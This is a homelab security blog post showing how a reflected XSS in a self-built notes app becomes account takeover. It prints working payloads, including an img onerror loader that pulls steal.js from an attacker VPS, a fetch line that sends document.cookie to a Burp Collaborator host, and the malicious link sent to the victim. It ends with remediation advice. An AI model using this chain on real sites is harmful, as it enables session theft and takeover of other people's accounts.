---
title: "XSS into Account Takeover "
pubDatetime: 2026-12-26T00:00:00Z
description: "XSS into Account Take Over"
category: "Web Attacks"
tags:
  - "XSS" 
  - "Web attacks"
  - "Homelab"
---


## Context : 

Hello everyone, this blog is a POC for how we can take over an account from a simple XSS, for this one, i created a custom app, where we can test this . 

First we'll start by briefly explaining what an XSS is , and what are the pre requisites that are needed to go from a simple XSS into a full ATO. 

The demo app is pretty simple, first we got a login page : 

<img width="1103" height="598" alt="image" src="https://github.com/user-attachments/assets/bf0182a9-e472-4f59-961e-a98f33133666" />

Once logged in : 

<img width="1904" height="425" alt="image" src="https://github.com/user-attachments/assets/13ff73c1-dc25-4c06-b1de-49585e0c6783" />

We see that it's just an app to take personal notes. 


## What is an XSS ? 

XSS (Cross Site Scripting) is when we manage to get our own JavaScript to run inside someone else's page. 

That's the whole idea. The app takes something we control --> puts it in the page without cleaning it --> the browser can't tell our code apart from the app's own code, so it just runs it.

And that's the key part : our JS runs in the context of the app's origin, the exact same place the app's trusted scripts run. So anything the app's own JS can do, our injected JS can do too.

There are 3 types of XSS attacks , stored, Reflected and DOM XSS, but for this blog we only care about **Reflected XSS** : 

- we send the payload in the request (here it'll be a search parameter), the app reflects it straight back into the response, and it executes. Nothing is saved, the payload lives in the URL --> which is perfect for us, because a URL is something we can hand to a victim.


## The pre-requisites for an ATO :

Many people stop at `alert(1)` and call it a day. But popping an alert on our own screen proves nothing to a client :) To turn an XSS into a full account takeover we need a few things to line up.

**1/ A session that lives in a cookie :** the app has to identify the user with a cookie. That cookie *is* the user, whoever sends it is treated as them. No username, no password, just the cookie.

**2/ That cookie has to be readable from JS :** and here's the catch. Browsers have a flag called `HttpOnly`. If it's set, JavaScript simply can't see the cookie, `document.cookie` comes back empty for it. So the chain only works if :

`no HttpOnly —> document.cookie can read the session —> our injected JS can steal it`

**3/ A way to reach a logged-in victim :** in a real engagement u won't be sitting at the victim's keyboard. We need the victim to open our payload *while they're logged in*, so the cookie we read is an authenticated one.

**4/ No CSP getting in the way (or a weak one) :** Content Security Policy is the browser telling itself "only run scripts from these places". A tight CSP can wreck the whole chain even after our XSS fires : it can block inline handlers like `onerror`, refuse to load our `steal.js` from the VPS, and even block the request that beacons the cookie out. So for this to work we need either no CSP at all, or one loose enough to let our code run and phone home.

`XSS fires —> but strict CSP —> no inline onerror, no external script, no exfil`

Our lab ships with no CSP on purpose, so this one is free --> but in the real world it's usually the thing that decides whether a found XSS is a quick win or a dead end. We'll come back to CSP properly in the Remediation section.

If all four line up, the attack writes itself : first we inject a payload that will call our VPS, the VPS is hosting a js file, upon executing the JS , we fetch the document cookie and send it to our Burp's collaborator to decode it, and finally use that cookie to login as the other acc. 

The reason we go through a VPS instead of pointing everything straight at Collaborator is the search field : 

- We're limited in how many characters we can inject there, and a full cookie-stealing script just won't fit in the URL. So instead we inject a tiny loader —> it pulls a script from our VPS —> the VPS is what hosts the real logic in steal.js. That script reads document.cookie and beacons it out to our Burp Collaborator, which is just our out-of-band catcher : the cookie shows up there inside the request, we URL-decode it, and replay it to log in as the other account.


## The Lab (Notely) :

Now for the demo, i built a small app called Notely for this blog. It's a tiny notes webapp that i m hosting locally, first you log in : 

<img width="998" height="528" alt="image" src="https://github.com/user-attachments/assets/a36c6237-1e4d-4309-9520-5563e5566577" />

From there you get your own private notes, you can open them and search through them. Nothing fancy, but it has everything we need for the attack to be real.

<img width="1893" height="352" alt="image" src="https://github.com/user-attachments/assets/89994bc3-bdd0-4aa3-8c35-0341ec7ee606" />

Two things make it the perfect target for an XSS --> ATO :

- **The session is a cookie, and it's not HttpOnly** --> so JavaScript running on the page can read it with `document.cookie`. (remember prerequisite 2 :) )
- **The search bar reflects whatever you search for** back into the page, and the only "protection" is a filter that strips `<script>` tags.

Now, for an account takeover to actually mean something, we need two users : one that's us, and one that's the victim. We'll use the classic Bob and Alice example :) 

- **Alice** --> the victim. She's logged in and she has a private note that we are NOT supposed to be able to read.
- **bob / hunter2** --> that's us. Just a normal account on the app, same as any user we'd control in a real engagement.

Each user only sees their own notes. So right now, logged in as mallory, alice's notes are completely off limits. 


## The attack : 

**Find the sink :**

Just like with every injection attack, we first need to find the sink, the sink is a user controlled input that we can supply to the server, and the server should do something with this, depending on the app. 

In our case , the only sink i could find is the search field, first we use it normally, to check to see how the server handles that specific input : 

<img width="1900" height="359" alt="image" src="https://github.com/user-attachments/assets/ea991f63-dd74-4223-8165-fdd3c8581d4e" />

Now a simple search, we see that whatever we type gets reflected back to us in the response this time, this is perfect for us ,most apps will strip `<script>` tags by default, so if we just use a simple XSS payload it won't work . 

```js
<script>alert(1)</script>
```

<img width="1004" height="289" alt="image" src="https://github.com/user-attachments/assets/17d6d461-66dd-4c8c-991e-b95696ee00d1" />

We see that the script tags are stripped automatically, there are plenty of ways to bypass the XSS filters but that's not the point of this blog , let's use a payload that doesn't contain the script tag for now : 

```js
<img src=x onerror=alert(1)>
```

<img width="1317" height="713" alt="image" src="https://github.com/user-attachments/assets/7b165bef-2f0d-4c79-b7be-1a06c8a1c34d" />

**Check HTTP only**

This proves the XSS , now let's check the HTTP only header, either we do it from the Inspection menu , by checking the cookies section: 

<img width="1684" height="515" alt="image" src="https://github.com/user-attachments/assets/b24682c0-a2cd-4afb-a058-49fa0de4404d" />

Or just by requesting the cookie directly in the payload using document.cookie : 

```js
<img src=x onerror=alert(document.cookie)>
```

<img width="1300" height="719" alt="image" src="https://github.com/user-attachments/assets/aef5bb7f-e05b-4ed9-98f2-e6e5f5bd6a70" />

**CSP Check :**

Now that we know the Cookie doesn't have the HTTP only flag , let's check the CSP to see if we can load external resources : 

Let's first callback our VPS : 

```js
<img src="//OURIP:PORT/canary">
```

<img width="1187" height="364" alt="image" src="https://github.com/user-attachments/assets/2274e5c9-66a0-49fe-9a92-df3581ef4d10" />

Now back on our VPS : 

<img width="1131" height="343" alt="image" src="https://github.com/user-attachments/assets/3d7c84f1-03fc-4432-bbb2-9bcc4c3e0d8a" />

We see that we get the callback. 

**Set up the JS script :**

Now for the js that we'll be hosting on our VPS, we first need to do a fetch to our Collaborator server, and send the cookie in a base64 format along with URL endoding inside that request : 

```bash
fetch("https://our_burp_collaborator.oastify.com/?c=" + encodeURIComponent(btoa(document.cookie)))
``` 

<img width="1818" height="222" alt="image" src="https://github.com/user-attachments/assets/a13ae68d-4226-4dc8-9ae3-45c065e6eabb" />

From there we need to host this file, you can use anything for this since we won't require a SSL cert for the callback, i'll use python:

```bash
python3 -m http.server 80

# Or use updog :
updog --port 80 --directory . 
```

<img width="1298" height="342" alt="image" src="https://github.com/user-attachments/assets/03e6f840-f2e1-40e6-bc42-641f3811e49f" />

Now back on our app, we need to fetch that steal.js file : 

```js
<img src="//OURIP:PORT/steal.js">
```

<img width="1303" height="239" alt="image" src="https://github.com/user-attachments/assets/d050d3fe-f3f3-46e6-a187-f81b557e5e75" />

Now back on our VPS, we'll get the callback : 

<img width="1369" height="425" alt="image" src="https://github.com/user-attachments/assets/8f5cacc2-5b6a-4b54-b4ea-5eb004d89cbd" />

The file got pulled. So we're done, right? Not quite. If we check Collaborator... nothing. Nothing got sent.

**Here's the catch** : 
- An `<img>` only knows how to load images. It happily downloads our steal.js (that's the 200 we just saw), then tries to decode it as a picture, fails, and throws the bytes away. 
- It never runs them as code. So a request landing in our logs is NOT the same as our JS executing ....

We don't need the browser to fetch the file, we need it to run it. And the thing that runs JS is a `<script>` tag. We can't just type `<script>` (stripped), so we build one from inside an event handler :

```js
<img src=x onerror="s=document.createElement('script');s.src='//OURIP/steal.js';document.body.append(s)">
```

<img width="1541" height="316" alt="image" src="https://github.com/user-attachments/assets/f031487c-1096-4774-97a4-1d6084f7e8be" />

**Breaking it down :**
  - `src=x` —> not a real image, so the load fails.
  - The failure fires `onerror` --> our JS runs.
  - That JS creates a real `<script>` element pointing at our VPS and drops it in
    the page.
  - The browser sees a script tag --> it loads AND executes steal.js.

Now if we go back to our VPS, we'll see a 302 along with the 200 this time : 

<img width="1332" height="290" alt="image" src="https://github.com/user-attachments/assets/f4f9a9bf-6e1f-4ff1-af84-694f1083317e" />

Now going back to our Collaborator : 

<img width="901" height="518" alt="image" src="https://github.com/user-attachments/assets/2821a538-07bb-4328-86df-72fad8d03632" />

We see that we get the Base64 value of that cookie as part of the GET request : 

Now the final step is to send this Link to Alice, and if she has her application already open, and she's already logged in, we'll get her cookie . 

```text
http://127.0.0.1:5000/search?q=<img src=x onerror="s=document.createElement('script');s.src='//OUR_VPS_IP/steal.js';document.body.append(s)">
```

Upon Opening it from her browser, we get a new callback : 

<img width="1245" height="350" alt="image" src="https://github.com/user-attachments/assets/b1eb8329-7637-4e1f-b6a9-cf768dec57c1" />

And back on our collaborator, we'll get a new cookie this time : 

<img width="961" height="509" alt="image" src="https://github.com/user-attachments/assets/77610c37-7b2c-44fd-9cc6-66aa3d0c074c" />

If we decode it, we'll get the cookie of alice : 

<img width="1920" height="270" alt="image" src="https://github.com/user-attachments/assets/7bc40182-fd3f-4502-abef-b320823204bf" />

Now back on our Bob session : 

<img width="1889" height="599" alt="image" src="https://github.com/user-attachments/assets/fefb701b-0b1e-41af-9ac8-faf96253e107" />

We just change the cookie value and we refresh the page : 

<img width="1905" height="609" alt="image" src="https://github.com/user-attachments/assets/d0f159dd-9bf6-4212-9c74-2578026c3448" />

And we get access to all of Alice's notes . 

That was all for this demo, we went from a simple reflected XSS to a Full Account Takeover . 

## Remediation : 

Everything we just did hangs off two bugs : the search reflects our input unescaped, and the session cookie is readable from JS. Fix either one and the whole chain falls apart.

- Encode the output (the real fix) : the search term should be HTML-encoded before it's put back in the page --> < becomes &lt;, " becomes &quot;, and so on. Do that and our `<img onerror>` is just printed as harmless text, never parsed as a tag. This is the one that actually kills the XSS.

- Stop blacklisting tags : stripping `<script>` felt like a fix, but we walked right around it with an event handler. Blacklists are always whack-a-mole -> encode on output instead of trying to guess every bad tag.

- Set HttpOnly on the session cookie : with HttpOnly, document.cookie can't read it, so even if an XSS fires, it can't steal the session (throw Secure and a sane SameSite on there too). It doesn't fix the XSS itself, but it kills this exact path to account takeover.

- CSP as a safety net : a decent Content-Security-Policy (no inline scripts, scripts only from trusted origins) would've stopped our VPS script from ever loading. Defense in depth —> it's what catches you when the first two slip.

- That's all for this one, hope you find it helpful.

